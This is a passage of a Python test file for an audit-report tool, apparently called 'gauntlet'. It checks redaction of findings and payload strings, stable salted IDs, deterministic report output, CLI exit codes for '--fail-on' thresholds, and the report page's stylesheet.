    finding whose bundle is missing must not print the fix a model wrote about the task."""
    run, pack = tmp_path / "run", make_pack(tmp_path, names=("alpha", "bravo"))
    bundle(os.path.join(pack, "alpha"), run / "ev", finding_id="pay-1a")
    searched = dict(confirmed=True, title="Confirmed by replay: pay", fix="Delete /api/debug/pay")
    write_json(run / "alpha.json", {"target": "alpha", "findings": [
        finding("GA703", evidence=["1.000 in 3", "evidence: evidence/x_alpha/pay-1a"], **searched)]})
    write_json(run / "bravo.json", {"target": "bravo", "findings": [
        finding("GA703", evidence=["1.000 in 3", "evidence: evidence/x_bravo/pay-2b"], **searched)]})
    m = model_of(run)
    confirmed = rows(m, "confirmed")
    assert sorted((r["task"], r.get("claim")) for r in confirmed) == [("alpha", "pay-1a"), ("bravo", None)]
    assert "debug/pay" in to_markdown(m) and "debug/pay" not in to_markdown(redact(m)) + to_json(redact(m))


def test_redacted_hostile_run_keeps_no_string_of_it(hostile):
    m = redact(model_of(hostile))
    m["subject"]["name"], m["subject"]["packs"] = "", []       # the pack keeps its name, whatever that is
    for t in m["tasks"]:
        t["pack"] = ""
    text = json.dumps(m, ensure_ascii=False)
    assert not [p for p in PAYLOADS if p not in ("---", "===") and p in text]


def test_redacted_ids_are_stable_and_not_a_plain_hash_of_the_name(tmp_path, daemon):
    daemon()
    run = tmp_path / "run"
    run_pack(make_pack(tmp_path), run, probe=False)
    ids = [t["redacted_id"] for t in model_of(run)["tasks"]]
    assert run_cli("--run", run, "--date", DATE) == 0          # writes report.json into the run directory
    assert [t["redacted_id"] for t in model_of(run)["tasks"]] == ids
    assert not any(hashlib.sha256(n.encode()).hexdigest()[:10] in i for n, i in zip(("alpha", "bravo", "charlie"), ids))
    salted = [t["redacted_id"] for t in model_of(run, salt="s")["tasks"]]
    write_json(run / "extra.json", {"target": "z", "findings": []})
    assert [t["redacted_id"] for t in model_of(run, salt="s")["tasks"]][:3] == salted != ids


# ------------------------------------------------------------------------------- determinism and the command line

def test_same_input_same_bytes(tmp_path, daemon, monkeypatch):
    with monkeypatch.context() as mp:
        install_daemon(mp, ("bravo",))
        run = tmp_path / "run"
        pack = make_pack(tmp_path)
        run_pack(pack, run / "pack")
        bundle(os.path.join(pack, "alpha"), run / "ev")
    digests = set()
    for seed in ("1", "2"):
        out, moved = tmp_path / ("out" + seed), tmp_path / ("moved" + seed)
        shutil.copytree(str(run), str(moved))
        subprocess.run([sys.executable, "-m", "gauntlet.cli", "report", "--run", str(moved), "--out", str(out),
                        "--date", DATE], check=True, env=dict(os.environ, PYTHONHASHSEED=seed), stdout=subprocess.DEVNULL)
        digests.add(tuple((out / n).read_bytes() for n in ("report.json", "report.md", "report.html")))
    assert len(digests) == 1
    pinned, later = model_of(run), build(load(str(run)), "2030-01-01")
    assert {k for k in pinned if pinned[k] != later[k]} == {"generated_at"}


def test_a_second_run_does_not_read_its_own_output(tmp_path, daemon):
    daemon()
    run = tmp_path / "run"
    run_pack(make_pack(tmp_path), run, probe=False)
    assert run_cli("--run", run, "--date", DATE) == 0
    first = (run / "report.html").read_bytes()
    assert run_cli("--run", run, "--date", DATE, "--redact") == 0
    assert (run / "redacted" / "report.html").exists()
    assert run_cli("--run", run, "--date", DATE) == 0
    assert (run / "report.html").read_bytes() == first


@pytest.mark.parametrize("level,code", [("CRITICAL", 1), ("high", 1), ("confirmed", 1), (None, 0)])
def test_fail_on_with_a_confirmed_hack(tmp_path, daemon, capsys, level, code):
    daemon(weak=("bravo",))
    run_pack(make_pack(tmp_path), tmp_path / "run")
    extra = ["--fail-on", level] if level else []
    assert run_cli("--run", tmp_path / "run", "--out", tmp_path / "o", *extra) == code
    out = capsys.readouterr().out
    assert "confirmed hacks       1 of 3 tasks tested (0 by all five criteria)" in out and "report.html" in out


def test_fail_on_confirmed_ignores_static_findings(tmp_path, daemon):
    daemon()
    run_pack(make_pack(tmp_path, names=SIX), tmp_path / "run", probe=False)
    run = ["--run", tmp_path / "run", "--date", DATE, "--fail-on"]
    assert run_cli(*(run + ["confirmed"])) == 0 and run_cli(*(run + ["LOW"])) == 1
    assert run_cli(*(run + ["nonsense"])) == 2


def test_single_file_is_enough(tmp_path, daemon):
    daemon()
    audit_json(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "a" / "x.json")
    assert run_cli("--run", tmp_path / "a" / "x.json") == 0
    assert sorted(os.listdir(str(tmp_path / "a"))) == ["report.html", "report.json", "report.md", "x.json"]
    assert read_json(tmp_path / "a" / "report.json")["subject"]["name"] == "alpha"


def test_page_is_one_file_that_prints_and_follows_the_theme():
    css = report_render.CSS
    assert "prefers-color-scheme:dark" in css and "@media print" in css and "max-width:760px" in css
    assert all(colour in css for colour in ("#DFE4E5", "#0F2A41", "#C0261C"))
    assert "url(" not in css and "@import" not in css
    # red marks confirmed holes and nothing else
    assert {s.strip() for s in re.findall(r"([^{}]+)\{[^{}]*var\(--(?:on-)?heat\)", css)} == {
        ".numbers .hot b,.numbers .hot .label", "tr.group.confirmed th", ".finding", ".mark"}
